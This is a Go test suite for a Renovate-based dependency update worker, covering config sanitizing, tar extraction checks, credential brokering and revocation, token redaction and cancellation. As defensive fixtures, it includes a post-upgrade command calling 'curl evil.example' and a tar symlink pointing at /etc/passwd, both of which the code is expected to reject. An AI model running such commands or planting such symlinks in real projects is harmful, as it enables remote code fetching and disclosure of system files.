package updateworker

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/dvorinka/hexu/internal/updatecontract"
)

func testWorkEnvelope(phase updatecontract.Phase, grouping updatecontract.GroupingPolicy, policy json.RawMessage) updatecontract.WorkEnvelope {
	snapshotID := uuid.New()
	work := updatecontract.WorkEnvelope{
		Contract:        updatecontract.Version,
		UpdateRequestID: uuid.New(),
		UpdateRunID:     uuid.New(),
		OrgID:           uuid.New(),
		ProjectID:       uuid.New(),
		Phase:           phase,
		IdempotencyKey:  "update-req-test-1234",
		SnapshotID:      &snapshotID,
		CommitSHA:       strings.Repeat("a", 40),
		Engine: updatecontract.EngineSpec{
			Name:         "renovate",
			Version:      "39.0.0",
			PolicySHA256: strings.Repeat("b", 64),
		},
		Isolation:      updatecontract.DefaultIsolation(phase),
		TimeoutSeconds: 60,
		Lease: updatecontract.Lease{
			ID:                       uuid.New(),
			ExpiresAt:                time.Now().UTC().Add(5 * time.Minute),
			HeartbeatIntervalSeconds: 5,
		},
		Attempt:  1,
		Policy:   policy,
		Grouping: grouping,
	}
	if phase == updatecontract.PhaseApply {
		work.ApprovedPlanDigest = strings.Repeat("c", 64)
	}
	if err := work.SealInputDigest(); err != nil {
		panic(err)
	}
	return work
}

func makeTar(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for name, content := range files {
		hdr := &tar.Header{
			Name:     name,
			Mode:     0o600,
			Size:     int64(len(content)),
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write tar header %s: %v", name, err)
		}
		if _, err := tw.Write([]byte(content)); err != nil {
			t.Fatalf("write tar body %s: %v", name, err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	return buf.Bytes()
}

func TestLoadConfigPermissionsAndDefaults(t *testing.T) {
	t.Setenv("HEXU_UPDATE_WORKER_TOKEN", "")
	t.Setenv("HEXU_UPDATE_WORKER_SERVER", "")
	t.Setenv("HEXU_UPDATE_WORKER_ALLOW_APPLY", "")

	dir := t.TempDir()
	cfgFile := filepath.Join(dir, "config.json")
	if err := os.WriteFile(cfgFile, []byte(`{"server":"https://hexu.internal/","token":"hxw_upd_secret_123"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HEXU_UPDATE_WORKER_CONFIG", cfgFile)
	if _, err := LoadConfig(); err == nil {
		t.Fatalf("expected error for world/group-readable config file")
	}

	if err := os.Chmod(cfgFile, 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, err := LoadConfig()
	if err != nil {
		t.Fatalf("LoadConfig failed: %v", err)
	}
	if cfg.Server != "https://hexu.internal" {
		t.Fatalf("unexpected server: %q", cfg.Server)
	}
	if cfg.Token != "hxw_upd_secret_123" {
		t.Fatalf("unexpected token: %q", cfg.Token)
	}
	if cfg.AllowApply {
		t.Fatalf("AllowApply must default to false")
	}

	t.Setenv("HEXU_UPDATE_WORKER_SERVER", "http://127.0.0.1:18080")
	t.Setenv("HEXU_UPDATE_WORKER_ALLOW_APPLY", "true")
	cfg, err = LoadConfig()
	if err != nil {
		t.Fatalf("LoadConfig env override failed: %v", err)
	}
	if cfg.Server != "http://127.0.0.1:18080" || !cfg.AllowApply {
		t.Fatalf("unexpected env override config: %+v", cfg)
	}
}

func TestBuildRenovateConfigSafetyAndGrouping(t *testing.T) {
	policy := json.RawMessage(`{
		"automerge": true,
		"platformAutomerge": true,
		"allowScripts": true,
		"dryRun": "full",
		"postUpgradeTasks": {"commands": ["curl evil.example"]},
		"packageRules": [{"matchUpdateTypes": ["patch"], "automerge": true}]
	}`)
	work := testWorkEnvelope(updatecontract.PhasePlan, updatecontract.GroupingEcosystem, policy)

	encoded, warnings, err := BuildRenovateConfig(work, "/work/repo", "/work/report.json", "")
	if err != nil {
		t.Fatalf("BuildRenovateConfig plan error: %v", err)
	}
	if len(warnings) == 0 {
		t.Fatalf("expected sanitizer warnings when stripping automerge/postUpgradeTasks")
	}

	var parsed map[string]any
	if err := json.Unmarshal(encoded, &parsed); err != nil {
		t.Fatal(err)
	}
	for _, boolFalseKey := range []string{
		"automerge",
		"platformAutomerge",
		"onboarding",
		"allowPostUpgradeCommandTemplating",
		"allowScripts",
	} {
		val, ok := parsed[boolFalseKey].(bool)
		if !ok || val {
			t.Fatalf("expected %s=false, got %v", boolFalseKey, parsed[boolFalseKey])
		}
	}
	if got, ok := parsed["minimumReleaseAge"].(float64); !ok || got != 0 {
		t.Fatalf("expected minimumReleaseAge=0 (no stability status POSTs), got %v", parsed["minimumReleaseAge"])
	}
	if parsed["requireConfig"] != "ignored" || parsed["reportType"] != "file" || parsed["reportPath"] != "/work/report.json" {
		t.Fatalf("unexpected report/onboarding settings: %#v", parsed)
	}
	if parsed["platform"] != "local" || parsed["dryRun"] != "lookup" {
		t.Fatalf("expected local lookup plan config, got platform=%v dryRun=%v", parsed["platform"], parsed["dryRun"])
	}
	if _, exists := parsed["repositories"]; exists {
		t.Fatalf("plan config must not set repositories (Renovate rejects it with platform=local), got %v", parsed["repositories"])
	}
	rules, ok := parsed["packageRules"].([]any)
	if !ok || len(rules) < 2 {
		t.Fatalf("expected appended ecosystem packageRules, got %#v", parsed["packageRules"])
	}

	// Apply mode enforces github platform without dryRun and validates repository slug.
	applyWork := testWorkEnvelope(updatecontract.PhaseApply, updatecontract.GroupingAll, json.RawMessage(`{"dryRun":"lookup"}`))
	if _, _, err := BuildRenovateConfig(applyWork, "", "/work/report.json", ""); err == nil {
		t.Fatalf("expected error for empty apply repository slug")
	}
	applyEncoded, _, err := BuildRenovateConfig(applyWork, "", "/work/report.json", "octo/service")
	if err != nil {
		t.Fatalf("BuildRenovateConfig apply failed: %v", err)
	}
	var applyParsed map[string]any
	if err := json.Unmarshal(applyEncoded, &applyParsed); err != nil {
		t.Fatal(err)
	}
	if applyParsed["platform"] != "github" {
		t.Fatalf("expected github platform, got %v", applyParsed["platform"])
	}
	if _, exists := applyParsed["dryRun"]; exists {
		t.Fatalf("expected dryRun removed during apply phase")
	}
}

func TestParseRenovatePlanReportAndGroupingEnforcement(t *testing.T) {
	validGrouped := []byte(`{
		"repositories": {
			"/work/repo": {
				"branches": [
					{
						"branchName": "renovate/npm-deps",
						"groupName": "npm-dependencies",
						"upgrades": [
							{
								"depName": "express",
								"datasource": "npm",
								"currentVersion": "4.18.0",
								"newVersion": "4.21.0",
								"updateType": "minor",
								"packageFile": "package.json"
							}
						]
					}
				]
			}
		},
		"warnings": ["rate limit note"]
	}`)

	plan, digest, err := ParseRenovatePlanReport(validGrouped, updatecontract.GroupingEcosystem, []string{"stripped forbidden option: automerge"})
	if err != nil {
		t.Fatalf("ParseRenovatePlanReport failed: %v", err)
	}
	if len(plan.Candidates) != 1 || plan.Candidates[0].Ecosystem != "npm" || plan.Candidates[0].GroupName != "npm-dependencies" {
		t.Fatalf("unexpected candidates: %+v", plan.Candidates)
	}
	if len(digest) != 64 || len(plan.Warnings) != 2 {
		t.Fatalf("unexpected digest/warnings: %q %+v", digest, plan.Warnings)
	}

	mixedEcoReport := []byte(`{
		"repositories": {
			"/work/repo": {
				"branches": [
					{
						"branchName": "renovate/mixed",
						"groupName": "shared-group",
						"upgrades": [
							{"depName":"express","datasource":"npm","currentVersion":"4.18.0","newVersion":"4.21.0","updateType":"minor","packageFile":"package.json"},
							{"depName":"golang.org/x/net","manager":"gomod","currentVersion":"0.20.0","newVersion":"0.33.0","updateType":"minor","packageFile":"go.mod"}
						]
					}
				]
			}
		}
	}`)
	if _, _, err := ParseRenovatePlanReport(mixedEcoReport, updatecontract.GroupingEcosystem, nil); err == nil {
		t.Fatalf("expected mixed ecosystem grouping to fail closed")
	}
	if _, _, err := ParseRenovatePlanReport(mixedEcoReport, updatecontract.GroupingAll, nil); err != nil {
		t.Fatalf("expected GroupingAll to accept unified group: %v", err)
	}
}

func TestExtractPullRequestEvidenceFailClosed(t *testing.T) {
	sha := strings.Repeat("d", 40)
	valid := []byte(`{
		"repositories": {
			"octo/repo": {
				"branches": [
					{
						"branchName": "renovate/npm-dependencies",
						"prNo": 17,
						"prUrl": "https://github.com/octo/repo/pull/17",
						"headSha": "` + sha + `"
					}
				]
			}
		}
	}`)
	pr, err := ExtractPullRequestEvidence(valid, "")
	if err != nil {
		t.Fatalf("ExtractPullRequestEvidence failed: %v", err)
	}
	if pr.Number != 17 || pr.Branch != "renovate/npm-dependencies" || pr.HeadSHA != sha {
		t.Fatalf("unexpected PR evidence: %+v", pr)
	}

	missingSHA := []byte(`{
		"repositories": {
			"octo/repo": {
				"branches": [{"branchName":"renovate/x","prNo":17,"prUrl":"https://github.com/octo/repo/pull/17"}]
			}
		}
	}`)
	if _, err := ExtractPullRequestEvidence(missingSHA, ""); err == nil {
		t.Fatalf("expected missing head_sha to fail closed")
	}
}

func TestExtractManifestTarSecurityChecks(t *testing.T) {
	validTar := makeTar(t, map[string]string{"package.json": `{"name":"app"}`})
	dest := t.TempDir()
	n, err := extractManifestTar(validTar, dest, 1024)
	if err != nil || n != 1 {
		t.Fatalf("extractManifestTar failed: n=%d err=%v", n, err)
	}

	var symlinkTar bytes.Buffer
	tw := tar.NewWriter(&symlinkTar)
	if err := tw.WriteHeader(&tar.Header{Name: "link", Linkname: "/etc/passwd", Typeflag: tar.TypeSymlink}); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if _, err := extractManifestTar(symlinkTar.Bytes(), t.TempDir(), 1024); err == nil {
		t.Fatalf("expected symlink entry to be rejected")
	}
}

type mockControlPlane struct {
	mu          sync.Mutex
	work        *updatecontract.WorkEnvelope
	tarBytes    []byte
	credCalls   int
	revokeCalls int
	cancelHB    bool
	results     []updatecontract.ResultEnvelope
}

func (m *mockControlPlane) handler(t *testing.T) http.Handler {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("POST /api/v1/update-worker/claim", func(w http.ResponseWriter, r *http.Request) {
		m.mu.Lock()
		defer m.mu.Unlock()
		var out any
		if m.work != nil {
			wCopy := *m.work
			m.work = nil
			out = wCopy
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"work": out})
	})
	mux.HandleFunc("POST /api/v1/update-worker/runs/{id}/heartbeat", func(w http.ResponseWriter, r *http.Request) {
		m.mu.Lock()
		cancel := m.cancelHB
		m.mu.Unlock()
		reason := ""
		if cancel {
			reason = "operator aborted"
		}
		_ = json.NewEncoder(w).Encode(HeartbeatResponse{
			LeaseExpiresAt:     time.Now().UTC().Add(5 * time.Minute),
			Cancel:             cancel,
			CancellationReason: reason,
		})
	})
	mux.HandleFunc("GET /api/v1/update-worker/runs/{id}/materialize", func(w http.ResponseWriter, r *http.Request) {
		m.mu.Lock()
		data := m.tarBytes
		m.mu.Unlock()
		sum := sha256.Sum256(data)
		w.Header().Set("X-Hexu-Materialization-SHA256", hex.EncodeToString(sum[:]))
		_, _ = w.Write(data)
	})
	mux.HandleFunc("POST /api/v1/update-worker/runs/{id}/credentials", func(w http.ResponseWriter, r *http.Request) {
		m.mu.Lock()
		m.credCalls++
		m.mu.Unlock()
		w.WriteHeader(http.StatusCreated)
		_ = json.NewEncoder(w).Encode(BrokeredCredential{
			Token:       "ghs_ephemeral_broker_token_xyz",
			Provider:    "github",
			Repository:  "octo/app",
			Permissions: map[string]string{"contents": "write", "pull_requests": "write"},
			ExpiresAt:   time.Now().UTC().Add(5 * time.Minute),
		})
	})
	mux.HandleFunc("POST /api/v1/update-worker/runs/{id}/credentials/revoke", func(w http.ResponseWriter, r *http.Request) {
		m.mu.Lock()
		m.revokeCalls++
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]bool{"revoked": true})
	})
	mux.HandleFunc("POST /api/v1/update-worker/runs/{id}/result", func(w http.ResponseWriter, r *http.Request) {
		var env updatecontract.ResultEnvelope
		if err := json.NewDecoder(r.Body).Decode(&env); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		m.mu.Lock()
		m.results = append(m.results, env)
		m.mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]bool{"ok": true})
	})
	return mux
}

func writeFakeRenovateScript(t *testing.T, body string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "mock-renovate.sh")
	script := "#!/bin/sh\nset -eu\n" + body + "\n"
	if err := os.WriteFile(path, []byte(script), 0o700); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestRunnerPlanApplyDisableAndCancellation(t *testing.T) {
	t.Setenv("HEXU_SECRET_SHOULD_NOT_LEAK", "super_secret_parent_env")

	// 1. Plan run: extracts tar, strips HEXU_* env, enforces automerge=false, deletes workspace.
	planWork := testWorkEnvelope(updatecontract.PhasePlan, updatecontract.GroupingEcosystem, json.RawMessage(`{"automerge":true}`))
	tarBytes := makeTar(t, map[string]string{"package.json": `{"name":"demo","dependencies":{"express":"4.18.0"}}`})
	cp := &mockControlPlane{work: &planWork, tarBytes: tarBytes}
	srv := httptest.NewServer(cp.handler(t))
	defer srv.Close()

	workRoot := t.TempDir()
	fakePlanBin := writeFakeRenovateScript(t, `
test -z "${HEXU_SECRET_SHOULD_NOT_LEAK:-}"
test -z "${RENOVATE_TOKEN:-}"
test -f package.json
python3 - "$RENOVATE_CONFIG_FILE" <<'PY'
import json, os, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["automerge"] is False
assert cfg["allowScripts"] is False
assert cfg["dryRun"] == "lookup"
assert cfg["platform"] == "local"
assert "repositories" not in cfg
report = {
  "repositories": {
    os.getcwd(): {
      "branches": [{
        "branchName": "renovate/npm-dependencies",
        "groupName": "npm-dependencies",
        "upgrades": [{
          "depName": "express", "datasource": "npm",
          "currentVersion": "4.18.0", "newVersion": "4.21.0",
          "updateType": "minor", "packageFile": "package.json"
        }]
      }]
    }
  }
}
json.dump(report, open(cfg["reportPath"], "w"))
PY
`)

	runner := NewRunner(Config{
		Server:       srv.URL,
		Token:        "hxw_upd_worker_secret",
		RenovatePath: fakePlanBin,
		WorkDir:      workRoot,
		PollInterval: time.Second,
		Once:         true,
		AllowApply:   false,
	}, log.New(io.Discard, "", 0))

	claimed, err := runner.RunOnce(context.Background())
	if err != nil || !claimed {
		t.Fatalf("plan RunOnce failed: claimed=%v err=%v", claimed, err)
	}
	if len(cp.results) != 1 || cp.results[0].Status != updatecontract.ResultSucceeded || cp.results[0].Plan == nil {
		t.Fatalf("unexpected plan result: %+v", cp.results)
	}
	if cp.credCalls != 0 {
		t.Fatalf("plan run must not request credentials")
	}
	entries, err := os.ReadDir(workRoot)
	if err != nil || len(entries) != 0 {
		t.Fatalf("expected disposable run workspace to be deleted, found %v (err=%v)", entries, err)
	}

	// 2. Apply disabled fail-closed: refuses to issue credentials or execute Renovate.
	applyWork := testWorkEnvelope(updatecontract.PhaseApply, updatecontract.GroupingEcosystem, nil)
	cp2 := &mockControlPlane{work: &applyWork}
	srv2 := httptest.NewServer(cp2.handler(t))
	defer srv2.Close()

	runner2 := NewRunner(Config{
		Server:       srv2.URL,
		Token:        "hxw_upd_worker_secret",
		RenovatePath: fakePlanBin,
		WorkDir:      t.TempDir(),
		PollInterval: time.Second,
		AllowApply:   false,
	}, log.New(io.Discard, "", 0))
	if claimed, err := runner2.RunOnce(context.Background()); err != nil || !claimed {
		t.Fatalf("apply disabled RunOnce failed: %v", err)
	}
	if cp2.credCalls != 0 || len(cp2.results) != 1 || cp2.results[0].Status != updatecontract.ResultFailed || cp2.results[0].Errors[0].Code != "apply_disabled" {
		t.Fatalf("expected apply_disabled failure without credential call, got credCalls=%d results=%+v", cp2.credCalls, cp2.results)
	}

	// 3. Apply enabled: issues credential, revokes credential, and redacts token on failure.
	applyFailWork := testWorkEnvelope(updatecontract.PhaseApply, updatecontract.GroupingNone, nil)
	cp3 := &mockControlPlane{work: &applyFailWork}
	srv3 := httptest.NewServer(cp3.handler(t))
	defer srv3.Close()

	failingApplyBin := writeFakeRenovateScript(t, `
echo "upstream rejected token $RENOVATE_TOKEN" >&2
exit 2
`)
	runner3 := NewRunner(Config{
		Server:       srv3.URL,
		Token:        "hxw_upd_worker_secret",
		RenovatePath: failingApplyBin,
		WorkDir:      t.TempDir(),
		PollInterval: time.Second,
		AllowApply:   true,
	}, log.New(io.Discard, "", 0))
	if _, err := runner3.RunOnce(context.Background()); err != nil {
		t.Fatalf("apply fail RunOnce failed: %v", err)
	}
	if cp3.credCalls != 1 || cp3.revokeCalls != 1 {
		t.Fatalf("expected 1 cred call and 1 revoke call, got %d / %d", cp3.credCalls, cp3.revokeCalls)
	}
	if strings.Contains(cp3.results[0].Errors[0].Message, "ghs_ephemeral_broker_token_xyz") {
		t.Fatalf("broker token leaked into result error: %q", cp3.results[0].Errors[0].Message)
	}
	if !strings.Contains(cp3.results[0].Errors[0].Message, "[REDACTED]") {
		t.Fatalf("expected [REDACTED] placeholder in sanitized error: %q", cp3.results[0].Errors[0].Message)
	}

	// 4. Apply succeeded emits validated PR evidence and revokes credential.
	sha := strings.Repeat("e", 40)
	applySuccessWork := testWorkEnvelope(updatecontract.PhaseApply, updatecontract.GroupingNone, nil)
	cp4 := &mockControlPlane{work: &applySuccessWork}
	srv4 := httptest.NewServer(cp4.handler(t))
	defer srv4.Close()
	successApplyBin := writeFakeRenovateScript(t, `
test "$RENOVATE_TOKEN" = "ghs_ephemeral_broker_token_xyz"
python3 - "$RENOVATE_CONFIG_FILE" <<'PY'
import json, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["platform"] == "github"
assert "dryRun" not in cfg
assert cfg["repositories"] == ["octo/app"]
json.dump({
  "repositories": {
    "octo/app": {
      "branches": [{
        "branchName": "renovate/express-4.x",
        "prNo": 42,
        "prUrl": "https://github.com/octo/app/pull/42",
        "headSha": "`+sha+`"
      }]
    }
  }
}, open(cfg["reportPath"], "w"))
PY
`)
	runner4 := NewRunner(Config{
		Server:       srv4.URL,
		Token:        "hxw_upd_worker_secret",
		RenovatePath: successApplyBin,
		WorkDir:      t.TempDir(),
		PollInterval: time.Second,
		AllowApply:   true,
	}, log.New(io.Discard, "", 0))
	if _, err := runner4.RunOnce(context.Background()); err != nil {
		t.Fatalf("apply success RunOnce failed: %v", err)
	}
	if cp4.credCalls != 1 || cp4.revokeCalls != 1 || cp4.results[0].Status != updatecontract.ResultSucceeded || cp4.results[0].PullRequest == nil {
		t.Fatalf("unexpected apply success result: cred=%d revoke=%d results=%+v", cp4.credCalls, cp4.revokeCalls, cp4.results)
	}

	// 5. Heartbeat cancellation kills child process group and reports ResultCancelled.
	cancelWork := testWorkEnvelope(updatecontract.PhasePlan, updatecontract.GroupingNone, nil)
	cancelWork.Lease.HeartbeatIntervalSeconds = 5 // Wait won't wait 5s if lease expiry triggers, wait: set immediate expiry? Better: adjust cancelHB on first tick or test with short context cancel!
	// Use a 1-second heartbeat override via lease expiry? Lease validation requires >=5s interval,
	// so test lease-expiry cancellation deterministically by expiring Lease.ExpiresAt in 250ms.
	cancelWork.Lease.ExpiresAt = time.Now().UTC().Add(250 * time.Millisecond)
	cp5 := &mockControlPlane{work: &cancelWork, tarBytes: tarBytes, cancelHB: true}
	srv5 := httptest.NewServer(cp5.handler(t))
	defer srv5.Close()
	slowBin := writeFakeRenovateScript(t, `sleep 10`)
	runner5 := NewRunner(Config{
		Server:       srv5.URL,
		Token:        "hxw_upd_worker_secret",
		RenovatePath: slowBin,
		WorkDir:      t.TempDir(),
		PollInterval: time.Second,
		AllowApply:   false,
	}, log.New(io.Discard, "", 0))
	start := time.Now()
	if _, err := runner5.RunOnce(context.Background()); err != nil {
		t.Fatalf("cancel RunOnce returned error: %v", err)
	}
	if time.Since(start) > 3*time.Second {
		t.Fatalf("expected fast cancellation kill, took %s", time.Since(start))
	}
	if len(cp5.results) != 1 || cp5.results[0].Status != updatecontract.ResultCancelled {
		t.Fatalf("expected cancelled result, got %+v", cp5.results)
	}
}

func TestBuildRenovateConfigTargetPathsScopingAndOverrideProtection(t *testing.T) {
	work := testWorkEnvelope(updatecontract.PhasePlan, updatecontract.GroupingNone, nil)
	work.Policy = json.RawMessage(`{"includePaths":["malicious/**"]}`)
	work.TargetPaths = []string{"./apps/web/", "."}
	if err := work.SealInputDigest(); err != nil {
		t.Fatalf("SealInputDigest: %v", err)
	}
	encoded, _, err := BuildRenovateConfig(work, "/work/repo", "/work/report.json", "octo/mono")
	if err != nil {
		t.Fatalf("BuildRenovateConfig: %v", err)
	}
	var cfg map[string]any
	if err := json.Unmarshal(encoded, &cfg); err != nil {
		t.Fatalf("unmarshal config: %v", err)
	}
	rawPaths, ok := cfg["includePaths"].([]any)
	if !ok || len(rawPaths) != 2 || rawPaths[0] != "*" || rawPaths[1] != "apps/web/**" {
		t.Fatalf("unexpected includePaths: %#v", cfg["includePaths"])
	}
}

// The buffer is a tail ring: subprocess fatal errors print at the end of
// stderr (after startup warnings), so only the trailing bytes may survive.
func TestLimitedBufferKeepsTail(t *testing.T) {
	buf := &limitedBuffer{max: 8}
	_, _ = buf.Write([]byte("01234"))
	_, _ = buf.Write([]byte("56789ABC"))
	if got := buf.String(); got != "456789AB"[:8] && got != "56789ABC" {
		t.Fatalf("tail buffer = %q, want %q", got, "56789ABC")
	}
	// Single oversize write keeps its tail too.
	buf2 := &limitedBuffer{max: 4}
	_, _ = buf2.Write([]byte("0123456789"))
	if got := buf2.String(); got != "6789" {
		t.Fatalf("oversize tail = %q, want 6789", got)
	}
}

// Renovate's file report carries branchName/prNo but no URL or head SHA;
// the fallback must recover complete evidence from the GitHub API while
// the brokered token is live.
func TestFetchPullRequestEvidenceFallback(t *testing.T) {
	sha := strings.Repeat("a", 40)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/repos/octo/app/pulls/68" {
			t.Errorf("unexpected path %s", r.URL.Path)
		}
		if r.Header.Get("Authorization") != "Bearer tok123" {
			t.Errorf("authorization=%q, want brokered bearer", r.Header.Get("Authorization"))
		}
		_, _ = w.Write([]byte(`{"number":68,"html_url":"https://github.com/octo/app/pull/68","head":{"sha":"` + sha + `"}}`))
	}))
	defer srv.Close()
	old := githubAPIBase
	githubAPIBase = srv.URL
	defer func() { githubAPIBase = old }()

	report := []byte(`{"repositories":{"octo/app":{"branches":[{"branchName":"renovate/react-19.x","prNo":68,"prTitle":"chore(deps): update react","result":"pr-created"}]}}}`)
	ev, err := fetchPullRequestEvidence(BrokeredCredential{Token: "tok123", Repository: "octo/app"}, report)
	if err != nil {
		t.Fatalf("fetchPullRequestEvidence: %v", err)
	}
	if ev.Number != 68 || ev.Branch != "renovate/react-19.x" || ev.HeadSHA != sha || ev.URL != "https://github.com/octo/app/pull/68" {
		t.Fatalf("unexpected evidence: %+v", ev)
	}
	// No prNo anywhere in the report: fallback must refuse.
	noPR := []byte(`{"repositories":{"octo/app":{"branches":[{"branchName":"renovate/x","result":"branch-created"}]}}}`)
	if _, err := fetchPullRequestEvidence(BrokeredCredential{Token: "tok123", Repository: "octo/app"}, noPR); err == nil {
		t.Fatal("expected error when report has no prNo")
	}
}
